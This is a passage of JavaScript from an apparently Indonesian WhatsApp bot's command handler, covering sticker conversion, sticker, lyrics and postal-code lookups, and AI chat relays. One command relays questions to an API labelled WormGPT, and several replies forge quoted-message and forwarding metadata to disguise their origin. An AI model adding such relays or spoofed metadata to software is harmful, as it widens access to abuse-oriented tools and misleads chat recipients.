          await reply(sock, jid, `> ✅ ꜱᴛɪᴄᴋᴇʀ ʙᴇʀʜᴀꜱɪʟ ᴅɪʀᴇɴᴀᴍᴇ!\n> ⬡ ᴘᴀᴄᴋ : \`${newPackname}\`\n> ⬡ ᴀᴜᴛʜᴏʀ : \`${newAuthor}\``, msg)
          await reactDone()
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ ʀᴇɴᴀᴍᴇ ꜱᴛɪᴄᴋᴇʀ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}`, msg)
          await reactDone()
        }
        break
      }

      //---------------------[ TOIMG / TOIMAGE ] -----------------------\\

      case 'toimg':
      case 'toimage': {

        try {
          const { downloadContentFromMessage } = await import('elynn-baileys')

          const _tictx = Object.values(realMsg || {})
            .map(v => v?.contextInfo?.quotedMessage).find(Boolean) || null
          const srcSticker = _tictx?.stickerMessage || realMsg?.stickerMessage || null

          if (!srcSticker) {
            return reply(sock, jid, `> ⬣ *ꜱᴛɪᴄᴋᴇʀ → ɢᴀᴍʙᴀʀ*\n> ⬡ ʀᴇᴘʟʏ ꜱᴛɪᴄᴋᴇʀ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ \`.toimg\``, msg)
          }

          await reactLoading()


          const sStream = await downloadContentFromMessage(srcSticker, 'sticker')
          let rawBuf = Buffer.alloc(0)
          for await (const chunk of sStream) rawBuf = Buffer.concat([rawBuf, chunk])

          const sharpMod = await import('sharp')
          const sharp = sharpMod.default || sharpMod



          function stripWebpExif(buf) {
            if (!Buffer.isBuffer(buf) || buf.length < 12) return buf
            if (buf.slice(0,4).toString('ascii') !== 'RIFF') return buf
            if (buf.slice(8,12).toString('ascii') !== 'WEBP') return buf

            const chunks = []
            let i = 12
            while (i < buf.length - 7) {
              const id = buf.slice(i, i+4).toString('ascii')
              const sz = buf.readUInt32LE(i+4)
              const padded = sz % 2 !== 0 ? sz + 1 : sz
              if (id !== 'EXIF') chunks.push(buf.slice(i, i+8+padded))

              if (id === 'VP8X' && chunks.length > 0) {
                const vp8x = Buffer.from(chunks[chunks.length-1])
                vp8x[8] = vp8x[8] & ~0x08
                chunks[chunks.length-1] = vp8x
              }
              i += 8 + padded
            }
            const body = Buffer.concat(chunks)
            const size = Buffer.alloc(4)
            size.writeUInt32LE(4 + body.length, 0)
            return Buffer.concat([Buffer.from('RIFF'), size, Buffer.from('WEBP'), body])
          }

          const cleanBuf = stripWebpExif(rawBuf)
          const isAnim = rawBuf.indexOf(Buffer.from('ANIM')) !== -1

          let pngBuf
          try {
            if (isAnim) {
              pngBuf = await sharp(cleanBuf, { animated: false }).png().toBuffer()
            } else {
              pngBuf = await sharp(cleanBuf).png().toBuffer()
            }
          } catch (sharpErr) {

            pngBuf = await sharp(rawBuf).png().toBuffer()
          }

          await sock.sendMessage(jid, {
            image: pngBuf,
            caption: `> 🖼️ ꜱᴛɪᴄᴋᴇʀ → ɢᴀᴍʙᴀʀ${isAnim ? ' *(ꜰʀᴀᴍᴇ 1 ᴅᴀʀɪ ᴀɴɪᴍᴀᴛᴇᴅ ꜱᴛɪᴄᴋᴇʀ)*' : ''}`
          }, { quoted: msg })

          await reactDone()
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ ᴋᴏɴᴠᴇʀꜱɪ ꜱᴛɪᴄᴋᴇʀ ᴋᴇ ɢᴀᴍʙᴀʀ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}`, msg)
          await reactDone()
        }
        break
      }

      //---------------------[ TOVID / TOVIDEO ] -----------------------\\

      case 'tovid':
      case 'tovideo': {

        try {
          const { downloadContentFromMessage } = await import('elynn-baileys')

          const _vals4 = Object.values(realMsg || {})
          const _quotedCtx4 = _vals4.map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null
          const srcSticker4 = _quotedCtx4?.stickerMessage || realMsg?.stickerMessage || null

          if (!srcSticker4) {
            return reply(sock, jid, `> ⬣ *ꜱᴛɪᴄᴋᴇʀ → ᴠɪᴅᴇᴏ*\n> ⬡ ʀᴇᴘʟʏ ᴀɴɪᴍᴀᴛᴇᴅ ꜱᴛɪᴄᴋᴇʀ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ \`.tovid\``, msg)
          }

          await reactLoading()

          const sStream4 = await downloadContentFromMessage(srcSticker4, 'sticker')
          let sBuf4 = Buffer.from([])
          for await (const chunk of sStream4) { sBuf4 = Buffer.concat([sBuf4, chunk]) }


          const isAnim4 = sBuf4.indexOf(Buffer.from('ANIM')) !== -1
          if (!isAnim4) {
            await reactDone()
            return reply(sock, jid, `> ⬣ ꜱᴛɪᴄᴋᴇʀ ɪɴɪ ʙᴜᴋᴀɴ ᴀɴɪᴍᴀᴛᴇᴅ ꜱᴛɪᴄᴋᴇʀ.\n> ⬡ ɢᴜɴᴀᴋᴀɴ \`.toimg\` ᴜɴᴛᴜᴋ ᴍᴇɴɢᴜʙᴀʜ ꜱᴛɪᴄᴋᴇʀ ʙɪᴀꜱᴀ ᴋᴇ ɢᴀᴍʙᴀʀ.`, msg)
          }


          const _fs4 = await import('fs')
          const _path4 = await import('path')
          const _os4 = await import('os')
          const { execSync: _execSync4 } = await import('child_process')
          const tmpDir4 = _os4.default?.tmpdir?.() || '/tmp'
          const tmpIn4 = _path4.default.join(tmpDir4, `tovid_in_${Date.now()}.webp`)
          const tmpOut4 = _path4.default.join(tmpDir4, `tovid_out_${Date.now()}.mp4`)

          try {
            _fs4.writeFileSync(tmpIn4, sBuf4)
            _execSync4(`ffmpeg -y -i "${tmpIn4}" -c:v libx264 -pix_fmt yuv420p -movflags +faststart "${tmpOut4}"`, { timeout: 30000 })
            const mp4Buf = _fs4.readFileSync(tmpOut4)
            await sock.sendMessage(jid, {
              video: mp4Buf,
              caption: `> 🎬 ᴀɴɪᴍᴀᴛᴇᴅ ꜱᴛɪᴄᴋᴇʀ → ᴠɪᴅᴇᴏ`
            }, { quoted: msg })
          } finally {
            try { _fs4.unlinkSync(tmpIn4) } catch {}
            try { _fs4.unlinkSync(tmpOut4) } catch {}
          }

          await reactDone()
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ ᴋᴏɴᴠᴇʀꜱɪ ꜱᴛɪᴄᴋᴇʀ ᴋᴇ ᴠɪᴅᴇᴏ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}`, msg)
          await reactDone()
        }
        break
      }

      //---------------------[ TOGIF ] -----------------------\\

case 'togif': {
        try {
          const { downloadContentFromMessage } = await import('elynn-baileys')

          const _vals5 = Object.values(realMsg || {})
          const _quotedCtx5 = _vals5.map(v => v?.contextInfo).find(c => c?.quotedMessage)?.quotedMessage || null
          const srcSticker5 = _quotedCtx5?.stickerMessage || realMsg?.stickerMessage || null

          if (!srcSticker5) {
            return reply(sock, jid, `> ⬣ *⁨**ꜱᴛɪᴄᴋᴇʀ → ɢɪꜰ** *\n> ⬡ ʀᴇᴘʟʏ ᴀɴɪᴍᴀᴛᴇᴅ ꜱᴛɪᴄᴋᴇʀ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ \`.togif\``, msg)
          }

          await reactLoading()

          const sStream5 = await downloadContentFromMessage(srcSticker5, 'sticker')
          let sBuf5 = Buffer.from([])
          for await (const chunk of sStream5) { sBuf5 = Buffer.concat([sBuf5, chunk]) }

          const isAnim5 = sBuf5.indexOf(Buffer.from('ANIM')) !== -1
          if (!isAnim5) {
            await reactDone()
            return reply(sock, jid, `> ⬣ ꜱᴛɪᴄᴋᴇʀ ɪɴɪ ʙᴜᴋᴀɴ ᴀɴɪᴍᴀᴛᴇᴅ ꜱᴛɪᴄᴋᴇʀ.`, msg)
          }

          const _fs = await import('fs')
          const _path = await import('path')
          const _os = await import('os')
          const { execSync } = await import('child_process')

          const tmpDir = _os.default?.tmpdir?.() || '/tmp'
          const uniqueId = Date.now()
          const tmpInWebp = _path.default.join(tmpDir, `togif_in_${uniqueId}.webp`)
          const tmpOutMp4 = _path.default.join(tmpDir, `togif_out_${uniqueId}.mp4`)

          try {
            _fs.writeFileSync(tmpInWebp, sBuf5)

            // Menggunakan FFmpeg untuk mengubah WebP langsung ke MP4 dengan codec h264 yuv420p standar WhatsApp
            // Menggunakan -pix_fmt yuv420p agar kompatibel dan bisa diputar di Android/iOS
            execSync(`ffmpeg -y -vcodec libwebp -i "${tmpInWebp}" -pix_fmt yuv420p -vf "scale=320:320:force_original_aspect_ratio=decrease,pad=320:320:(ow-iw)/2:(oh-ih)/2:color=black" -c:v libx264 -crf 20 -an "${tmpOutMp4}"`, { stdio: 'ignore', timeout: 30000 })

            if (_fs.existsSync(tmpOutMp4)) {
              const mp4Buf = _fs.readFileSync(tmpOutMp4)
              
              // Dikirim sebagai video dengan playback true (Akan terdeteksi sebagai GIF yang bisa diputar)
              await sock.sendMessage(jid, {
                video: mp4Buf,
                gifPlayback: true,
                caption: `> 🎞️ ᴀɴɪᴍᴀᴛᴇᴅ ꜱᴛɪᴄᴋᴇʀ → ɢɪꜰ`
              }, { quoted: msg })
            } else {
              throw new Error('Gagal menghasilkan file MP4.')
            }

          } catch (ffmpegError) {
            // Jika FFmpeg panel gagal total, gunakan fallback alternatif kirim dokumen GIF menggunakan sharp
            const sharp = (await import('sharp')).default
            const gifBuf = await sharp(sBuf5, { animated: true }).resize(240, 240).toFormat('gif').toBuffer()
            
            await sock.sendMessage(jid, {
              document: gifBuf,
              mimetype: 'image/gif',
              fileName: `togif_${Date.now()}.gif`,
              caption: `> 🎞️ ᴀɴɪᴍᴀᴛᴇᴅ ꜱᴛɪᴄᴋᴇʀ → ɢɪꜰ (Fallback Document)`
            }, { quoted: msg })
          } finally {
            try { _fs.unlinkSync(tmpInWebp) } catch {}
            try { _fs.unlinkSync(tmpOutMp4) } catch {}
          }

          await reactDone()
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ɢᴀɢᴀʟ ᴋᴏɴᴠᴇʀꜱɪ ꜱᴛɪᴄᴋᴇʀ ᴋᴇ ɢɪꜰ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}`, msg)
          await reactDone()
        }
        break
      }

            //---------------------[ COMBOT / TELEGRAMSTICKER ] -----------------------\\

            case 'combot':
      case 'telegramsticker': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇɴᴄᴀʀɪᴀɴ ꜱᴛɪᴄᴋᴇʀ ᴛᴇʟᴇɢʀᴀᴍ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴄᴏᴍʙᴏᴛ ᴊᴏᴍᴏᴋ`', msg)
        try {
          const tautanApiPencarianStikerTelegram = `https://api.cuki.biz.id/api/sticker/combot?apikey=${cukiApiKey}&q=${encodeURIComponent(text.trim())}&page=1`
          const responApiPencarianStikerTelegram = await axios.get(tautanApiPencarianStikerTelegram)
          if (responApiPencarianStikerTelegram.data && responApiPencarianStikerTelegram.data.statusCode === 200 && responApiPencarianStikerTelegram.data.status) {
            const daftarPaketStikerTelegram = responApiPencarianStikerTelegram.data.data.results || []
            if (daftarPaketStikerTelegram.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ꜱᴛɪᴄᴋᴇʀ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ǫᴜᴇʀʏ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)
            const paketStikerTelegramUtamaYangDipilih = daftarPaketStikerTelegram[0]
            let teksInformasiPaketStikerTelegram = `> 乂 *𝗧𝗘𝗟𝗘𝗚𝗥𝗔𝗠 𝗦𝗧𝗜𝗖𝗞𝗘𝗥\n\n`
            teksInformasiPaketStikerTelegram += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ᴘᴀᴄᴋ* ]\n`
            teksInformasiPaketStikerTelegram += `│ ⬡ ᴊᴜᴅᴜʟ : \`${paketStikerTelegramUtamaYangDipilih.title}\`\n`
            teksInformasiPaketStikerTelegram += `│ ⬡ ᴛᴏᴛᴀʟ ꜱᴛɪᴋᴇʀ : \`${paketStikerTelegramUtamaYangDipilih.total_stickers}\`\n`
            teksInformasiPaketStikerTelegram += `╰─⬣\n\n`
            teksInformasiPaketStikerTelegram += `> ⬡ ɢᴡ ʙᴀᴋᴀʟ ᴋɪʀɪᴍɪɴ ʙᴇʙᴇʀᴀᴘᴀ ꜱᴀᴍᴘᴇʟ ꜱᴛɪᴋᴇʀɴʏᴀ ᴀᴊᴀ. ᴋᴀʟᴀᴜ ᴍᴀᴜ ꜰᴜʟʟ ᴘᴀᴄᴋ, ʟᴀɴɢꜱᴜɴɢ ᴀᴅᴅ ᴋᴇ ᴛᴇʟᴇɢʀᴀᴍ ᴘᴀᴋᴀɪ ᴛᴏᴍʙᴏʟ ᴅɪ ʙᴀᴡᴀʜ.`
            const pesanInteraktifPaketStikerTelegram = {
              body: { text: teksInformasiPaketStikerTelegram.trim() },
              footer: { text: `✦ ᴄᴏᴍʙᴏᴛ sᴛɪᴄᴋᴇʀ sʏsᴛᴇᴍ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_url',
                    buttonParamsJson: JSON.stringify({
                      display_text: `ᴀᴅᴅ ᴛᴏ ᴛᴇʟᴇɢʀᴀᴍ`,
                      url: paketStikerTelegramUtamaYangDipilih.add_sticker_url,
                      merchant_url: paketStikerTelegramUtamaYangDipilih.add_sticker_url
                    })
                  }
                ]
              }
            }
            const kutipanPalsuPaketStikerTelegram = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            const pesanKirimPaketStikerTelegram = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifPaketStikerTelegram
                }
              }
            }, { quoted: kutipanPalsuPaketStikerTelegram, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimPaketStikerTelegram.message, { messageId: pesanKirimPaketStikerTelegram.key.id })

            const batasMaksimalKirimStikerFallbackProxy = paketStikerTelegramUtamaYangDipilih.sticker_urls.length > 5 ? 5 : paketStikerTelegramUtamaYangDipilih.sticker_urls.length
            for (let indeksKirimStikerFallbackProxy = 0; indeksKirimStikerFallbackProxy < batasMaksimalKirimStikerFallbackProxy; indeksKirimStikerFallbackProxy++) {
              try {
                const tautanStikerSatuanAsliDariTelegram = paketStikerTelegramUtamaYangDipilih.sticker_urls[indeksKirimStikerFallbackProxy]
                const tautanStikerMelewatiProxyServer = `https://wsrv.nl/?url=${encodeURIComponent(tautanStikerSatuanAsliDariTelegram)}&output=webp`
                const responBufferStikerMelewatiProxy = await axios.get(tautanStikerMelewatiProxyServer, { responseType: 'arraybuffer', timeout: 15000 })
                const _rawStikerProxy = Buffer.from(responBufferStikerMelewatiProxy.data)
                const bufferStikerSatuanSiapKirimMelewatiProxy = addExifToSticker(_rawStikerProxy)
                await sock.sendMessage(jid, {
                  sticker: bufferStikerSatuanSiapKirimMelewatiProxy,
                  contextInfo: {
                    isForwarded: true,
                    forwardingScore: 9999999,
                    forwardedNewsletterMessageInfo: {
                      newsletterJid: config.channelId,
                      newsletterName: config.channelName,
                      serverMessageId: 143
                    }
                  }
                })
                await new Promise(waktuJedaPengirimanStikerTelegramProxy => setTimeout(waktuJedaPengirimanStikerTelegramProxy, 1500))
              } catch (errorMengirimStikerSatuan) {
                continue
              }
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesPencarianStikerTelegramLengkapProxy) {
          console.error(errorProsesPencarianStikerTelegramLengkapProxy)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ LIRIK / LYRICS ] -----------------------\\

      case 'lirik':
      case 'lyrics': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴊᴜᴅᴜʟ ʟᴀɢᴜ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ ʟɪʀɪᴋɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʟɪʀɪᴋ ʟᴏᴠᴇ ꜱᴛᴏʀʏ ᴛᴀʏʟᴏʀ ꜱᴡɪꜰᴛ`', msg)
        try {
          const tautanApiPencarianLirikLagu = `https://api.cuki.biz.id/api/tools/lirik?apikey=${cukiApiKey}&title=${encodeURIComponent(text.trim())}`
          const responApiPencarianLirikLagu = await axios.get(tautanApiPencarianLirikLagu)
          if (responApiPencarianLirikLagu.data && responApiPencarianLirikLagu.data.statusCode === 200) {
            const dataHasilPencarianLirikLagu = responApiPencarianLirikLagu.data.results
            let teksHasilPencarianLirikLagu = `> 乂 *𝗟𝗜𝗥𝗜𝗞 𝗟𝗔𝗚𝗨\n\n`
            teksHasilPencarianLirikLagu += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ ʟᴀɢᴜ* ]\n`
            teksHasilPencarianLirikLagu += `│ ⬡ ᴊᴜᴅᴜʟ : \`${dataHasilPencarianLirikLagu.title}\`\n`
            teksHasilPencarianLirikLagu += `│ ⬡ ᴀʀᴛɪꜱ : \`${dataHasilPencarianLirikLagu.artist}\`\n`
            teksHasilPencarianLirikLagu += `│ ⬡ ᴀʟʙᴜᴍ : \`${dataHasilPencarianLirikLagu.album}\`\n`
            teksHasilPencarianLirikLagu += `│ ⬡ ᴅᴜʀᴀꜱɪ : \`${dataHasilPencarianLirikLagu.duration}\`\n`
            teksHasilPencarianLirikLagu += `╰─⬣\n\n`
            teksHasilPencarianLirikLagu += `╭─[ ✦ *ʟɪʀɪᴋ* ]\n`
            teksHasilPencarianLirikLagu += `│ ${dataHasilPencarianLirikLagu.lyrics.split('\n').join('\n│ ')}\n`
            teksHasilPencarianLirikLagu += `╰─⬣`
            const pesanInteraktifPencarianLirikLagu = {
              body: { text: teksHasilPencarianLirikLagu.trim() },
              footer: { text: `✦ ʟʏʀɪᴄs ꜰɪɴᴅᴇʀ sʏsᴛᴇᴍ` },
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              },
              nativeFlowMessage: {
                buttons: [
                  {
                    name: 'cta_copy',
                    buttonParamsJson: JSON.stringify({
                      display_text: `📋 ᴄᴏᴘʏ ʟɪʀɪᴋ`,
                      id: "copy_lyrics_text",
                      copy_code: dataHasilPencarianLirikLagu.lyrics
                    })
                  }
                ]
              }
            }
            const pesanKirimPencarianLirikLagu = generateWAMessageFromContent(jid, {
              viewOnceMessage: {
                message: {
                  messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
                  interactiveMessage: pesanInteraktifPencarianLirikLagu
                }
              }
            }, { quoted: msg, userJid: sock.user.jid })
            await sock.relayMessage(jid, pesanKirimPencarianLirikLagu.message, { messageId: pesanKirimPencarianLirikLagu.key.id })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesPencarianLirikLagu) {
          console.error(errorProsesPencarianLirikLagu)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ KODEPOS ] -----------------------\\

      case 'kodepos': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ᴅᴀᴇʀᴀʜ ᴀᴛᴀᴜ ᴋᴏᴛᴀ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴀʀɪ ᴋᴏᴅᴇ ᴘᴏꜱɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴋᴏᴅᴇᴘᴏꜱ ᴊᴀᴋᴀʀᴛᴀ`', msg)
        try {
          const tautanApiPencarianKodePos = `https://api.cuki.biz.id/api/tools/kodepos?apikey=${cukiApiKey}&form=${encodeURIComponent(text.trim())}`
          const responApiPencarianKodePos = await axios.get(tautanApiPencarianKodePos)
          if (responApiPencarianKodePos.data && responApiPencarianKodePos.data.statusCode === 200 && responApiPencarianKodePos.data.status) {
            const dataHasilPencarianKodePos = responApiPencarianKodePos.data.data || []
            if (dataHasilPencarianKodePos.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴅᴀᴛᴀ ᴋᴏᴅᴇ ᴘᴏꜱ ʏᴀɴɢ ᴅɪᴛᴇᴍᴜᴋᴀɴ ᴜɴᴛᴜᴋ ᴅᴀᴇʀᴀʜ ᴛᴇʀꜱᴇʙᴜᴛ.', msg)
            let teksHasilPencarianKodePos = `> 乂 *ɪɴꜰᴏ ᴋᴏᴅᴇ ᴘᴏꜱ\n\n`
            teksHasilPencarianKodePos += `> ⬡ ᴘᴇɴᴄᴀʀɪᴀɴ : \`${responApiPencarianKodePos.data.query.toUpperCase()}\`\n`
            teksHasilPencarianKodePos += `> ⬡ ᴛᴏᴛᴀʟ ᴅᴀᴛᴀ : \`${responApiPencarianKodePos.data.count}\`\n\n`
            const batasMaksimalTampilKodePos = dataHasilPencarianKodePos.length > 15 ? 15 : dataHasilPencarianKodePos.length
            for (let indeksDataKodePos = 0; indeksDataKodePos < batasMaksimalTampilKodePos; indeksDataKodePos++) {
              const dataLokasiSatuKodePos = dataHasilPencarianKodePos[indeksDataKodePos]
              teksHasilPencarianKodePos += `╭─[ ✦ *${dataLokasiSatuKodePos.kodepos}* ]\n`
              teksHasilPencarianKodePos += `│ ⬡ ᴅᴇꜱᴀ : \`${dataLokasiSatuKodePos.desa}\`\n`
              teksHasilPencarianKodePos += `│ ⬡ ᴋᴇᴄᴀᴍᴀᴛᴀɴ : \`${dataLokasiSatuKodePos.kecamatan}\`\n`
              teksHasilPencarianKodePos += `│ ⬡ ᴋᴏᴛᴀ : \`${dataLokasiSatuKodePos.kota}\`\n`
              teksHasilPencarianKodePos += `│ ⬡ ᴘʀᴏᴠɪɴꜱɪ : \`${dataLokasiSatuKodePos.provinsi}\`\n`
              teksHasilPencarianKodePos += `╰─⬣\n\n`
            }
            if (dataHasilPencarianKodePos.length > 15) {
              teksHasilPencarianKodePos += `> ⬣ ʜᴀꜱɪʟ ᴅɪʙᴀᴛᴀꜱɪ 15 ᴅᴀᴛᴀ ᴛᴇʀᴀᴛᴀꜱ ʙɪᴀʀ ɢᴀᴋ ᴋᴇᴘᴀɴᴊᴀɴɢᴀɴ.`
            }
            const kutipanPalsuPencarianKodePos = { key: { fromMe: false, participant: '0@s.whatsapp.net', remoteJid: 'status@broadcast' }, message: { conversation: '𝗘𝗟𝗜𝗡𝗡 𝗕𝗢𝗧 𝗔𝗣𝗜' } }
            await sock.sendMessage(jid, {
              text: teksHasilPencarianKodePos.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: kutipanPalsuPencarianKodePos })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorProsesPencarianKodePos) {
          console.error(errorProsesPencarianKodePos)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ VENICE ] -----------------------\\

      case 'venice': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀᴛᴀɴʏᴀᴀɴ ᴀɴᴅᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴠᴇɴɪᴄᴇ ꜱɪᴀᴘᴀ ᴋᴀʀᴛɪɴɪ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/ai/venice?apikey=${cukiApiKey}&prompt=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200) {
            const rawAnswer = response.data.results.result
            const headerText = '> 乂 *ᴠᴇɴɪᴄᴇ — ᴀɪ*'
            if (hasRichStructure(rawAnswer)) {
              const rich = new AIRich(sock)
              rich.setTitle(headerText)
              for (const seg of buildRichSegments(rawAnswer)) {
                if (seg.type === 'code') rich.addCode(seg.language, seg.content)
                else if (seg.type === 'table') rich.addTable(seg.rows)
                else if (seg.type === 'text' && seg.content) rich.addText(seg.content)
              }
              await rich.send(jid, { quoted: msg })
            } else {
              const formatted = formatGptReplyAsText(rawAnswer)
              await reply(sock, jid, `${headerText}\n\n${formatted}`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ WORMGPT ] -----------------------\\

      case 'wormgpt': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴘᴇʀᴛᴀɴʏᴀᴀɴ ᴀɴᴅᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴡᴏʀᴍɢᴘᴛ ʜᴀʟᴏ`', msg)
        try {
          const response = await axios.get(`https://api.cuki.biz.id/api/ai/wormgpt?apikey=${cukiApiKey}&question=${encodeURIComponent(text)}`)
          if (response.data && response.data.statusCode === 200 && response.data.status) {
            const rawAnswer = response.data.data.response
            const headerText = '> 乂 *ᴡᴏʀᴍ — ɢᴘᴛ*'
            if (hasRichStructure(rawAnswer)) {
              const rich = new AIRich(sock)
              rich.setTitle(headerText)
              for (const seg of buildRichSegments(rawAnswer)) {
                if (seg.type === 'code') rich.addCode(seg.language, seg.content)
                else if (seg.type === 'table') rich.addTable(seg.rows)
                else if (seg.type === 'text' && seg.content) rich.addText(seg.content)
              }
              await rich.send(jid, { quoted: msg })
            } else {
              const formatted = formatGptReplyAsText(rawAnswer)
              await reply(sock, jid, `${headerText}\n\n${formatted}`, msg)
            }
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ BROADCAST / BC ] -----------------------\\

      case 'broadcast':
      case 'bc': {
        if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)
